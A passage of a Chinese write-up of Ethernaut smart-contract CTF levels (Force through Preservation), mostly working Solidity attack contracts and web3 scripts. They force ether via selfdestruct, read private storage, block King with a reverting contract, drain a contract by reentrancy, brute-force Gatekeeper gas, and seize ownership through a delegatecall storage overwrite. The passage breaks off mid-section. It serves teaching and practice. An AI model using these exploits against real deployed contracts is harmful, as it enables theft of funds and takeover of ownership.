问题剩下，怎么调用`Delegate`里的`pwn()`，在`web3.js`中可以通过`web3.eth.abi.encodeFunctionSignature('pwn()')`获得调用`pwn()`的`ABI`，然后把这个`ABI`放到`data`中做交易即可

首先看看原`owner`

```js
await contract.owner()
// '0xB7f8BC63BbcaD18155201308C8f3540b07f84F5e'
```

然后委托调用`pwn()`

```js
var contract2 = new web3.eth.Contract(contract.abi, contract.address);
const sk = 'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80';
const tx = {
    gas: 300000,
    to: contract.address,
    data: web3.eth.abi.encodeFunctionSignature('pwn()')
};
var sign = await web3.eth.accounts.signTransaction(tx, sk);
var result = await web3.eth.sendSignedTransaction(sign.rawTransaction);
```

再看看`owner`

```js
await contract.owner()
'0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

提交即可

![](./images/12.webp)

参见 [The Parity Wallet Hack Explained](https://blog.openzeppelin.com/on-the-parity-wallet-multisig-hack-405a8c12e8f7)

# 07_Force

有些合约就是拒绝你的付款,就是这么任性 `¯\_(ツ)_/¯`

这一关的目标是使合约的余额大于0

这可能有帮助:

- Fallback 方法
- 有时候攻击一个合约最好的方法是使用另一个合约.
- 阅读上方的帮助页面, [“Beyond the console”](https://ethernaut.openzeppelin.com/help) 部分

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Force {/*

                   MEOW ?
         /\_/\   /
    ____/ o o \
  /~____  =ø= /
 (______)__m_m)

*/}
```

（这不是什么都没写吗-）

可以在攻击合约中调用自毁函数`selfdestruct`发起强制转账，参考：[这里](https://learnblockchain.cn/article/3331)

部署攻击合约：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Hack {
  address payable vicAddr = payable(0xf41B47c54dEFF12f8fE830A411a09D865eBb120E);

  constructor() {}

  function transfer() public payable {
    payable(address(this)).transfer(msg.value);
  }

  function hack() public {
    selfdestruct(vicAddr);
  }

  receive() external payable {}
}
```

PS：没有`receive`函数的话转钱好像会报错，另外收钱的函数还要加`payable`（部署后在Remix中这个函数的按钮会显示红色），参考：[这里](https://www.cnblogs.com/Fortunater/p/14335187.html)和[这里](https://docs.soliditylang.org/zh/v0.8.17/security-considerations.html#id5)

Remix中在`以太币数量`上填点钱（这里输入到合约中是`msg.value`），然后点击`transfer`转账，确认攻击合约收到钱后点`hack`触发自毁，然后把钱转到题目合约中

再查看题目合约的余额

```js
await web3.eth.getBalance(contract.address)
// '100'
```

提交

![](./images/13.webp)

# 08_Vault

打开 vault 来通过这一关!

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Vault {
  bool public locked;
  bytes32 private password;

  constructor(bytes32 _password) {
    locked = true;
    password = _password;
  }

  function unlock(bytes32 _password) public {
    if (password == _password) {
      locked = false;
    }
  }
}
```

翻了一下[这里](https://www.cnblogs.com/forkroad/p/16410381.html)虽然说`bytes`没有内置比较函数，但试了一下`==`是可行的（可能是因为`bytes32`直接定了长度，所以直接比较内存），所以应该不是`==`的漏洞

那应该就是`password`的问题，本来设想可以找到这个合约部署的区块来获得`_password`的输入，但是生成实例的交易只是生成实例的，部署的区块应该是平台开始的时候的那堆区块，翻起来有点麻烦，就算了

后来发现`web3.eth.getStorageAt`可以直接获得合约的内存，包括私有变量，所以可以直接获得`bytes32 private password`，提交解锁，具体参考：[这里](https://ethereum.stackexchange.com/questions/133851/is-it-safe-to-create-a-password-in-a-smart-contract)

```js
var password = await web3.eth.getStorageAt(contract.address, 1);
await contract.unlock(password);
await contract.locked()
// false
```

提交即可

![](./images/14.webp)

[zk-SNARKs](https://blog.ethereum.org/2016/12/05/zksnarks-in-a-nutshell/)

PS：马克一下折腾时用到的一些命令，万一以后有用

```js
// 拿合约ByteCode
// 在线反汇编：https://ethervm.io/decompile/
await web3.eth.getCode(contract.address)
// 拿区块，默认最上一块，否则输入块号
var block = await web3.eth.getBlock();
// 拿输入，需要拿交易数据，交易Hash可以在区块信息中拿到
(await web3.eth.getTransaction(block.transactions[0])).input;
// 拿合约号、输出等信息
(await web3.eth.getTransactionReceipt(block.transactions[0])).contractAddress
```

# 09_King

下面的合约表示了一个很简单的游戏: 任何一个发送了高于目前价格的人将成为新的国王. 在这个情况下, 上一个国王将会获得新的出价, 这样可以赚得一些以太币. 看起来像是庞氏骗局.

这么有趣的游戏, 你的目标是攻破他.

当你提交实例给关卡时, 关卡会重新申明王位. 你需要阻止他重获王位来通过这一关.

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract King {

  address king;
  uint public prize;
  address public owner;

  constructor() payable {
    owner = msg.sender;
    king = msg.sender;
    prize = msg.value;
  }

  receive() external payable {
    require(msg.value >= prize || msg.sender == owner);
    payable(king).transfer(msg.value);
    king = msg.sender;
    prize = msg.value;
  }

  function _king() public view returns (address) {
    return king;
  }
}
```

搞了一下多线程，好像不太行

提交一次可以把`prize`清零，盲猜是`owner`转了个`value=0`，由于`msg.sender == owner`所以一定能过`require`，防不住啊

在`king = msg.sender`前还夹了个`transfer`，所以转换一下思路，如果可以引发`transfer`报错，就不会执行`king = msg.sender`，而前面`Force`里提了“没有`receive`函数的话转钱好像会报错”，所以搞个没有`receive`的攻击合约向题目合约打钱即可

由于没有`receive`，所以在攻击合约中用`transfer`会报错，可以转用`call`函数然后设`value`，另把`constructor`设`payable`可以在Remix部署时转入钱，不过由于可以把`prize`清零所以在这里用处并不大

攻击合约：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Hack {
  address payable vicAddr = payable(0x400890FeB77E0e555D02f8969CA00850f65B96D2);

  constructor() payable {}

  function hack() public payable returns(bytes memory) {
    (bool success, bytes memory data) = vicAddr.call{value: msg.value}('');
    require(success);
    return data;
  }

  function ng() public payable {
    vicAddr.transfer(msg.value);
  }
}
```

首先看原`king`

```js
await contract._king()
// '0x9A676e781A523b5d0C0e43731313A708CB607508'
(await contract.prize()).words[0]
// 13008896
```

提交一下，没通过但是无所谓，再看看`prize`

```js
(await contract.prize()).words[0]
// 0
```

归零了，然后部署攻击合约，

调`ng`的话会NG，因为没有`receive`，可以调`call`，设个`0`以上的`value`然后`hack`即可

PS：后来试过即使有`receive`，如果`receive`里面的逻辑太复杂也会退回，因为`transfer`有2300的Gas限制

再看看`king`

```js
await contract._king()
// '0x95775fD3Afb1F4072794CA4ddA27F2444BCf8Ac3'
```

变成了合约地址，这时向题目合约转点钱看看

```js
await contract.send(0)
```

如无意外会报`Transaction reverted without a reason string`，然后提交即可

![](./images/15.webp)

参见: [King of the Ether](https://www.kingoftheether.com/thrones/kingoftheether/index.html) 和 [King of the Ether Postmortem](http://www.kingoftheether.com/postmortem.html)

# 10_Re-entrancy

这一关的目标是偷走合约的所有资产.

这些可能有帮助:

- 不可信的合约可以在你意料之外的地方执行代码.
- Fallback methods
- 抛出/恢复 bubbling
- 有的时候攻击一个合约的最好方式是使用另一个合约.
- 查看上方帮助页面, [“Beyond the console”](https://ethernaut.openzeppelin.com/help) 部分

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import 'openzeppelin-contracts-06/math/SafeMath.sol';

contract Reentrance {

  using SafeMath for uint256;
  mapping(address => uint) public balances;

  function donate(address _to) public payable {
    balances[_to] = balances[_to].add(msg.value);
  }

  function balanceOf(address _who) public view returns (uint balance) {
    return balances[_who];
  }

  function withdraw(uint _amount) public {
    if(balances[msg.sender] >= _amount) {
      (bool result,) = msg.sender.call{value:_amount}("");
      if(result) {
        _amount;
      }
      balances[msg.sender] -= _amount;
    }
  }

  receive() external payable {}
}
```

由题目名可知是重入攻击，关于重入攻击，在[WTF-Solidity](https://github.com/AmazingAng/WTF-Solidity/tree/main/S01_ReentrancyAttack)上有很详细的介绍，建议去康康

大概意思是，在题目合约向我攻击合约转账时，会调用攻击合约的`receive`或`fallback`函数，在`receive`或`fallback`执行完毕后才会继续`call`后面的操作，

注意到扣款操作（`balances[msg.sender] -= _amount`）在`call`之后，所以如果攻击合约的`receive`或`fallback`中也调用`withdraw`，则会在`call`还没结束时调用`withdraw`，于是可实现在上一笔`withdraw`还没扣款就又可以取款

然后这一笔`withdraw`里的`call`又触发我`receive`或`fallback`中的`withdraw`，所以可以达到循环提款且不用扣款

偷一个图方便理解

![](./images/16.webp)

顺便偷一个`receive`和`fallback`的调用逻辑

![](./images/17.webp)

理解原理后开始攻击，先看看题目合约余额

```js
await web3.eth.getBalance(contract.address)
// '1000000000000000'
```

数额不大，设个`value = 1000000000000000`，一次抽干

攻击合约：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Reentrance {
  function balances() external;
  function donate(address _to) payable external;
  function balanceOf(address _who) view external;
  function withdraw(uint _amount) external;
}

contract Hack {
  Reentrance r;
  address payable vicAddr = payable(0x524F04724632eED237cbA3c37272e018b3A7967e);
  uint value = 1000000000000000;

  constructor() payable {
    r = Reentrance(vicAddr);
  }

  function hack() public payable {
    r.donate{value: value}(address(this));
    r.withdraw(value);
  }

  receive() external payable {
    if (vicAddr.balance > 0) {
      r.withdraw(value);
    }
  }
}
```

部署时记得转入`1000000000000000 Wei`

`hack`后再看余额

```js
await web3.eth.getBalance(contract.address)
// '0'
```

归零，提交

![](./images/18.webp)

- [Checks-Effects-Interactions pattern](https://solidity.readthedocs.io/en/develop/security-considerations.html#use-the-checks-effects-interactions-pattern)
- 比如 [ReentrancyGuard](https://docs.openzeppelin.com/contracts/2.x/api/utils#ReentrancyGuard) 或 [PullPayment](https://docs.openzeppelin.com/contracts/2.x/api/payment#PullPayment)
- 合约 [Source 1](https://diligence.consensys.net/blog/2019/09/stop-using-soliditys-transfer-now/) [Source 2](https://forum.openzeppelin.com/t/reentrancy-after-istanbul/1742).
- 参见 [15 lines of code that could have prevented TheDAO Hack](https://blog.openzeppelin.com/15-lines-of-code-that-could-have-prevented-thedao-hack-782499e00942).

# 11_Elevator

电梯不会让你达到大楼顶部, 对吧?

这可能有帮助:

- 有的时候 solidity 不是很擅长保存 promises.
- 这个 `电梯` 期待被用在一个 `建筑` 里.

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Building {
  function isLastFloor(uint) external returns (bool);
}

contract Elevator {
  bool public top;
  uint public floor;

  function goTo(uint _floor) public {
    Building building = Building(msg.sender);

    if (! building.isLastFloor(_floor)) {
      floor = _floor;
      top = building.isLastFloor(floor);
    }
  }
}
```

`Building(msg.sender)`传入的是我的地址，所以可以控制`isLastFloor`

然后看要求是对于同一个输入，`isLastFloor`第一次要返回`false`，第二次返回`true`，那就与输入无关就好了

攻击合约

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Elevator {
  function top() external;
  function floor() external;
  function goTo(uint _floor) external;
}

contract Building {
  Elevator e;
  address vicAddr = 0x033488800Ae672726c34620D4Bd817E1590d4cDc;
  bool coin = true;

  constructor() {
    e = Elevator(vicAddr);
  }

  function isLastFloor(uint f) public returns (bool) {
    coin = !coin;
    return coin;
  }

  function hack() public {
    e.goTo(1);
  }
}
```

部署时会报`Warning: Unused function parameter`，不用管

```js
await contract.top()
// true
```

提交

![](./images/19.webp)

阅读 [Solidity’s documentation](http://solidity.readthedocs.io/en/develop/contracts.html#view-functions)

# 12_Privacy

这个合约的制作者非常小心的保护了敏感区域的 storage.

解开这个合约来完成这一关.

这些可能有帮助:

- 理解 storage 的原理
- 理解 parameter parsing 的原理
- 理解 casting 的原理

Tips:

- 记住 metamask 只是个普通的工具. 如果它有问题,可以使用别的工具. 进阶的操作应该包括 remix, 或是你自己的 web3 提供者.

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Privacy {

  bool public locked = true;
  uint256 public ID = block.timestamp;
  uint8 private flattening = 10;
  uint8 private denomination = 255;
  uint16 private awkwardness = uint16(block.timestamp);
  bytes32[3] private data;

  constructor(bytes32[3] memory _data) {
    data = _data;
  }

  function unlock(bytes16 _key) public {
    require(_key == bytes16(data[2]));
    locked = false;
  }

  /*
    A bunch of super advanced solidity algorithms...

      ,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`
      .,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,
      *.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^         ,---/V\
      `*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.    ~|__(o.o)
      ^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'  UU  UU
  */
}
```

首先根据[Vault](https://tover.xyz/p/Ethernaut-note/#08-Vault)知道可以使用`web3.eth.getStorageAt`获取合约的内存，问题就剩下怎么找到`bytes16(data[2])`了

首先看看Solidity的内存分布，可以参考[这里](https://learnblockchain.cn/books/geth/part7/storage.html#%E7%B4%A7%E5%87%91%E5%AD%98%E5%82%A8)的紧凑存储，大概意思是内存中存到Slot的顺序和代码中指定的顺序一致，但是存的时候会在保证顺序的前提下尽量把一个Slot填满，即如果可以找到两个（定长）变量合起来长度小于256 bits的话，就会把两个存在同一个Slot，靠前面的变量会存在内存较低的位置

分析一下可得这个合约的内存为（注：地址`255 -> 0`）

```
0: 0(255) | locked(1)
1: ID(256)
2: 0(224) | awkwardness(16) | denomination(8) | flattening(8)
3: data[0](256)
4: data[1](256)
5: data[2](256)
```

这样的话`data[2]`就应该拿`web3.eth.getStorageAt(contract.address, 5)`

但实际上解锁需要的是`bytes16(data[2])`，所以还需要一个类型转换

根据[这里](https://learnblockchain.cn/article/6446)的说法，Solidity中`bytes`是从高位填起，转换的话应该是拿`data[2]`的高16字节

所以

```js
var res = '0x' + (await web3.eth.getStorageAt(contract.address, 5)).substr(2, 32);
await contract.unlock(res);
(await contract.locked()).toString()
// 'false'
```

提交即可

![](./images/20.webp)

文章: [How to read Ethereum contract storage](https://medium.com/aigang-network/how-to-read-ethereum-contract-storage-44252c8af925)

# 13_Gatekeeper One

越过守门人并且注册为一个参赛者来完成这一关.

这可能有帮助:

- 想一想你在 Telephone 和 Token 关卡学到的知识.
- 你可以在 solidity 文档中更深入的了解 `gasleft()` 函数 (参见 [here](https://docs.soliditylang.org/en/v0.8.3/units-and-global-variables.html) 和 [here](https://docs.soliditylang.org/en/v0.8.3/control-structures.html#external-function-calls)).

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GatekeeperOne {

  address public entrant;

  modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }

  modifier gateTwo() {
    require(gasleft() % 8191 == 0);
    _;
  }

  modifier gateThree(bytes8 _gateKey) {
      require(uint32(uint64(_gateKey)) == uint16(uint64(_gateKey)), "GatekeeperOne: invalid gateThree part one");
      require(uint32(uint64(_gateKey)) != uint64(_gateKey), "GatekeeperOne: invalid gateThree part two");
      require(uint32(uint64(_gateKey)) == uint16(uint160(tx.origin)), "GatekeeperOne: invalid gateThree part three");
    _;
  }

  function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
    entrant = tx.origin;
    return true;
  }
}
```

## GateOne

`gateOne`其实就是前面的[Telephone](https://tover.xyz/p/Ethernaut-note/#04-Telephone)，抄过来即可。

但攻击合约我改了一下，为了在调试中减少合约部署的次数，把攻击对象地址等都设成了变量

`hack.sol`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface GatekeeperOne  {
  function enter(bytes8 _gateKey) payable external;
}

contract Hack {
  constructor() {}

  function hack(uint256 g, address a, bytes8 b) public {
    address vicAddr = payable(a);
    GatekeeperOne go = GatekeeperOne(vicAddr);
    go.enter{gas: g}(b);
  }

  receive() external payable {}
}
```

## GateTwo

大概是到`gateTwo`函数的`require`里，剩下的`gas`要是`8191`的倍数，其实这里枚举输入进去的`gas`即可。

实际操作过程中会有一些坑，第一坑是，如果用MateMask交易的话，他好像会帮我计算一个最节省的`gas`，导致`hack`里面的`{gas: g}`不起作用，估计是太抠了，到`go.enter{gas: g}(b)`这里不够`gas`了？

用Python打则没问题，所以

```python
from web3 import Web3, HTTPProvider
import json
import time

chainId = int(1337)
RPC_url = 'http://localhost:8545'
web3 = Web3(HTTPProvider(RPC_url))

state = web3.is_connected()
print(state)
if not state:
    exit(-1)
player = '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
sk = 'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80'
account = web3.eth.account.from_key(sk)
print(web3.eth.get_balance(player))

hackAbi = '[{"inputs":[{"internalType":"uint256","name":"g","type":"uint256"},{"internalType":"address","name":"a","type":"address"},{"internalType":"bytes8","name":"b","type":"bytes8"}],"name":"hack","outputs":[],"stateMutability":"nonpayable","type":"function"},{"inputs":[],"stateMutability":"nonpayable","type":"constructor"},{"stateMutability":"payable","type":"receive"}]'
hackAbi = json.loads(hackAbi)
hackAddress = '0x40918Ba7f132E0aCba2CE4de4c4baF9BD2D7D849'
hackContract = web3.eth.contract(abi=hackAbi, address=hackAddress)

gAddr = '0x5E3d0fdE6f793B3115A9E7f5EBC195bbeeD35d6C'
for i in range(200, 500):
    functionEncode = hackContract.encodeABI(fn_name="hack", args=[819100 + i, gAddr, b'aaaaaaaa'])
    nonce = int(web3.eth.get_transaction_count(account.address))
    tx = {
        'chainId': chainId,
        'nonce': nonce,
        'gasPrice': int(5000000),
        'gas': int(5000000),
        'value': int(0),
        'from': player,
        'to': hackAddress,
        'data': functionEncode,
    }
    try:
        sign = web3.eth.account.sign_transaction(tx, sk)
        hashTx = web3.eth.send_raw_transaction(sign.rawTransaction).hex()
        print('[Log] Sending transaction ...')
        result = web3.eth.wait_for_transaction_receipt(hashTx)
        print(result)
    except Exception as e:
        print(i)
        if e.args[0]['data']['message'] != 'Error: Transaction reverted without a reason string':
            print(e)
            break
# 256
```

以上`hackAbi`和`hackAddress`填上攻击合约`hack.sol`部署后的ABI和地址，`gAddr`填上题目合约地址，最后测出来需要输入的`gas`是`8191 * n + 256`

还有另一个坑是，如果我用题目源码在Remix上面自己编一遍的话，会发现消耗的`gas`会不一样，比如我用Remix上的`0.8.0`编出来，测了一下需要`8191 * n + 426`，明显和题目编的不一样

## GateThree

`GateThree`就是[Privacy](https://tover.xyz/p/Ethernaut-note/#12-Privacy)的内容，首先需要根据[这里](https://learnblockchain.cn/article/6446)的知识复习一下变量在内存的存储方式

如果把`_gateKey`划分成`gk7 | gk6 | ... | gk0`这8个Bytes的话，`uint64(_gateKey)`就是直接把这8个Bytes转成数字

第一个条件中，`uint32(uint64(_gateKey))`就是`gk3 | gk2 | gk1 | gk0`这4个Bytes，`uint16(uint64(_gateKey)`就是`gk1 | gk0`这2个Bytes，现在要两者相等，就是要`gk3`和`gk2`都是`\x00`

第二个条件中，`uint32(uint64(_gateKey)) != uint64(_gateKey)`就是要`gk7 | gk6 | gk5 | gk4`这4个Bytes不全为`\x00`

第三个条件中，`uint16(uint160(tx.origin)`就是`tx.origin`的最低2个Bytes，`uint32(uint64(_gateKey))`上面说了等于`gk1 | gk0`，所以就是要`gk1 | gk0`等于`tx.origin`的最低2个Bytes

所以根据分析

```python
from web3 import Web3, HTTPProvider
import json
import time

chainId = int(1337)
RPC_url = 'http://localhost:8545'
web3 = Web3(HTTPProvider(RPC_url))

state = web3.is_connected()
print(state)
if not state:
    exit(-1)
player = '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
sk = 'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80'
account = web3.eth.account.from_key(sk)
print(web3.eth.get_balance(player))

hackAbi = '[{"inputs":[{"internalType":"uint256","name":"g","type":"uint256"},{"internalType":"address","name":"a","type":"address"},{"internalType":"bytes8","name":"b","type":"bytes8"}],"name":"hack","outputs":[],"stateMutability":"nonpayable","type":"function"},{"inputs":[],"stateMutability":"nonpayable","type":"constructor"},{"stateMutability":"payable","type":"receive"}]'
hackAbi = json.loads(hackAbi)
hackAddress = '0x40918Ba7f132E0aCba2CE4de4c4baF9BD2D7D849'
hackContract = web3.eth.contract(abi=hackAbi, address=hackAddress)

gAddr = '0x5E3d0fdE6f793B3115A9E7f5EBC195bbeeD35d6C'
functionEncode = hackContract.encodeABI(fn_name="hack", args=[819100 + 256, gAddr, b'aaaa\x00\x00' + bytes.fromhex(player[-4:])])
nonce = int(web3.eth.get_transaction_count(account.address))
tx = {
    'chainId': chainId,
    'nonce': nonce,
    'gasPrice': int(5000000),
    'gas': int(5000000),
    'value': int(0),
    'from': player,
    'to': hackAddress,
    'data': functionEncode,
}
try:
    sign = web3.eth.account.sign_transaction(tx, sk)
    hashTx = web3.eth.send_raw_transaction(sign.rawTransaction).hex()
    print('[Log] Sending transaction ...')
    result = web3.eth.wait_for_transaction_receipt(hashTx)
    print(result)
except Exception as e:
    print(e)
```

回到题目中看看

```js
await contract.entrant()
// '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

提交即可

# 14_Gatekeeper Two

这个守门人带来了一些新的挑战, 同样的需要注册为参赛者来完成这一关

这可能有帮助:

- 想一想你从上一个守门人那学到了什么.
- 第二个门中的 `assembly` 关键词可以让一个合约访问非原生的 vanilla solidity 功能. 参见 [here](http://solidity.readthedocs.io/en/v0.4.23/assembly.html) . `extcodesize` 函数可以用来得到给定地址合约的代码长度 - 你可以在这个页面学习到更多 [yellow paper](https://ethereum.github.io/yellowpaper/paper.pdf).
- `^` 符号在第三个门里是位操作 (XOR), 在这里是代表另一个常见的位操作 (参见 [here](http://solidity.readthedocs.io/en/v0.4.23/miscellaneous.html#cheatsheet)). Coin Flip 关卡也是一个很好的参考.

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GatekeeperTwo {

  address public entrant;

  modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }

  modifier gateTwo() {
    uint x;
    assembly { x := extcodesize(caller()) }
    require(x == 0);
    _;
  }

  modifier gateThree(bytes8 _gateKey) {
    require(uint64(bytes8(keccak256(abi.encodePacked(msg.sender)))) ^ uint64(_gateKey) == type(uint64).max);
    _;
  }

  function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
    entrant = tx.origin;
    return true;
  }
}
```

首先`gateOne`和上一关类似，略了

`gateTwo`调用了个[内联汇编](https://docs.soliditylang.org/en/v0.4.23/assembly.html)，但代码不长，所以还不用慌

`extcodesize(caller())`大概意思是调用者的合约的代码长度，一般来说能做调用的话起码会有调用的代码，所以代码长度都应该大于`0`，但有一种情况例外，就是合约创建时在`contract`中调用，这时因为合约还没部署完成，所以不会查到代码长度，参考：[这里](https://ethereum.stackexchange.com/questions/45095/how-could-msg-sender-tx-origin-and-extcodesizecaller-0-be-true)

`gateThree`就是算个异或，`msg.sender`在攻击合约中就是`address(this)`，所以在攻击代码中算出`_gateKey`为

```
uint64 gk = uint64(bytes8(keccak256(abi.encodePacked(this)))) ^ type(uint64).max;
```

然后发送时转成`bytes8`即可

参考代码

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface GatekeeperTwo  {
  function enter(bytes8 _gateKey) external;
}

contract Hack {
  constructor() {
    address vicAddr = 0xeC4cFde48EAdca2bC63E94BB437BbeAcE1371bF3;
    GatekeeperTwo gt = GatekeeperTwo(vicAddr);
    uint64 gk = uint64(bytes8(keccak256(abi.encodePacked(this)))) ^ type(uint64).max;
    gt.enter(bytes8(gk));
  }
}
```

回到题目中

```js
await contract.entrant()
// '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

提交即可

![](./images/21.webp)

额

# 15_Naught Coin

NaughtCoin 是一种 ERC20 代币，而且您已经持有这些代币。问题是您只能在 10 年之后才能转移它们。您能尝试将它们转移到另一个地址，以便您可以自由使用它们吗？通过将您的代币余额变为 0 来完成此关卡。

这可能有用

- [ERC20标准](https://github.com/ethereum/EIPs/blob/master/EIPS/eip-20.md)
- [OpenZeppelin仓库](https://github.com/OpenZeppelin/zeppelin-solidity/tree/master/contracts)

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import 'openzeppelin-contracts-08/token/ERC20/ERC20.sol';

 contract NaughtCoin is ERC20 {

  // string public constant name = 'NaughtCoin';
  // string public constant symbol = '0x0';
  // uint public constant decimals = 18;
  uint public timeLock = block.timestamp + 10 * 365 days;
  uint256 public INITIAL_SUPPLY;
  address public player;

  constructor(address _player)
  ERC20('NaughtCoin', '0x0') {
    player = _player;
    INITIAL_SUPPLY = 1000000 * (10**uint256(decimals()));
    // _totalSupply = INITIAL_SUPPLY;
    // _balances[player] = INITIAL_SUPPLY;
    _mint(player, INITIAL_SUPPLY);
    emit Transfer(address(0), player, INITIAL_SUPPLY);
  }

  function transfer(address _to, uint256 _value) override public lockTokens returns(bool) {
    super.transfer(_to, _value);
  }

  // Prevent the initial owner from transferring tokens until the timelock has passed
  modifier lockTokens() {
    if (msg.sender == player) {
      require(block.timestamp > timeLock);
      _;
    } else {
     _;
    }
  }
}
```

首先关于ERC20可以参考[WTF Solidity](https://www.wtf.academy/solidity-application/ERC20/)

先看余额

```js
(await contract.balanceOf(player)).toString()
'1000000000000000000000000'
```

题目覆写了父类`ERC20`的转账函数`transfer`，加了个`lockTokens`，而且`lockTokens`的时间设置看着好像没问题。

翻文档可以知道`ERC20`还有另一个转账函数是`transferFrom`，而这个函数没被题目函数覆写，所以可以考虑跳过题目合约直接调用`transferFrom`转账。

直接调用transferFrom会报`ERC20: insufficient allowance`，参考[这里](https://ethereum.stackexchange.com/questions/148102/getting-fail-with-error-erc20-insufficient-allowance)可知要调用`approve`授权

```js
await contract.approve(player, await contract.INITIAL_SUPPLY())
```

在MetaMask批准一下，然后转账

```js
await contract.transferFrom(player, contract.address, await contract.balanceOf(player))
```

再看余额

```js
(await contract.balanceOf(player)).toString()
'0'
```

提交即可

![](./images/22.webp)

# 16_Preservation

该合约利用库合约保存 2 个不同时区的时间戳。合约的构造函数输入两个库合约地址用于保存不同时区的时间戳。

通关条件：尝试取得合约的所有权（`owner`）。

可能有帮助的注意点：

1. 深入了解 `Solidity` 官网文档中底层方法 `delegatecall` 的工作原理，它如何在链上和库合约中的使用该方法，以及执行的上下文范围。
2. 理解 `delegatecall` 的上下文保留的含义
3. 理解合约中的变量是如何存储和访问的
4. 理解不同类型之间的如何转换

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Preservation {

  // public library contracts
  address public timeZone1Library;
  address public timeZone2Library;
  address public owner;
  uint storedTime;
  // Sets the function signature for delegatecall
  bytes4 constant setTimeSignature = bytes4(keccak256("setTime(uint256)"));

  constructor(address _timeZone1LibraryAddress, address _timeZone2LibraryAddress) {
    timeZone1Library = _timeZone1LibraryAddress;
    timeZone2Library = _timeZone2LibraryAddress;
    owner = msg.sender;
  }

  // set the time for timezone 1
  function setFirstTime(uint _timeStamp) public {
    timeZone1Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
  }

  // set the time for timezone 2
  function setSecondTime(uint _timeStamp) public {
    timeZone2Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
  }
}

// Simple library contract to set the time
contract LibraryContract {

  // stores a timestamp
  uint storedTime;

  function setTime(uint _time) public {
    storedTime = _time;
  }
}
```

先看一下`owner`，不是我

```js
await contract.owner()
'0x59b670e9fA9D0A427751Af201D676719a970857b'
```

在[Delegation](https://tover.xyz/p/Ethernaut-note/#06-Delegation)中已经接触过委托调用，委托调用大概的特点是，调用外部合约的代码，但是修改自己合约的内存变量，关于委托调用的更多知识可以参考[WTF Solidity](https://github.com/AmazingAng/WTF-Solidity/tree/main/23_Delegatecall)

在WTF其中提到`合约B必须和目标合约C的变量存储布局必须相同`，然而题目的合约明显就布局不一样，可以测一下会发生什么，随便调用一下`setFirstTime`

```js
await contract.timeZone1Library()
// '0xCe85503De9399D4dECa3c0b2bb3e9e7CFCBf9C6B'
await web3.eth.getStorageAt(contract.address, 0)
// '0x000000000000000000000000ce85503de9399d4deca3c0b2bb3e9e7cfcbf9c6b'

await contract.setFirstTime(123)

await contract.timeZone1Library()
// '0x000000000000000000000000000000000000007B'
await web3.eth.getStorageAt(contract.address, 0)
// '0x000000000000000000000000000000000000000000000000000000000000007b'
```

可以发现`timeZone1Library`变量已经变成我从`setFirstTime`传进去的参数，就是说，`delegatecall`修改自己合约中的变量并不是按变量名修改，而是按内存地址修改

在`LibraryContract` 中第一个变量是`storedTime`（256 bits），而在`Preservation` 中第一个变量是`timeZone1Library`（256 bits），在使用`delegatecall`调用`LibraryContract`的`setTime`时，他会去寻找被认为是`storedTime`的第一个变量，但实际在`Preservation`合约中的第一个变量是`timeZone1Library`，所以最终改的是`timeZone1Library`，（有点绕）

于是就可以自己怼一个攻击合约，在攻击合约中修改`owner`，然后用上面方法把`timeZone1Library`改成攻击合约的地址，最后再调用一次`setFirstTime`获得权限

参考攻击合约（注意变量布局要和题目合约一致）

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Hack {

  address public timeZone1Library;
  address public timeZone2Library;
  address public owner;
  uint storedTime;

  constructor() {}

  function setTime(uint _time) public {
    address player = 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266;
    owner = player;
  }
}
```

然后设一次时间覆盖`timeZone1Library`的地址，由于`setFirstTime`在测试的时候被污染了，所以用`setSecondTime`，或者重开也行

```js
var hack = '0xdbC43Ba45381e02825b14322cDdd15eC4B3164E6';
await contract.setSecondTime(hack);
await web3.eth.getStorageAt(contract.address, 0)
// '0x000000000000000000000000dbc43ba45381e02825b14322cddd15ec4b3164e6'
```

然后调用`setFirstTime`获取权限

```js
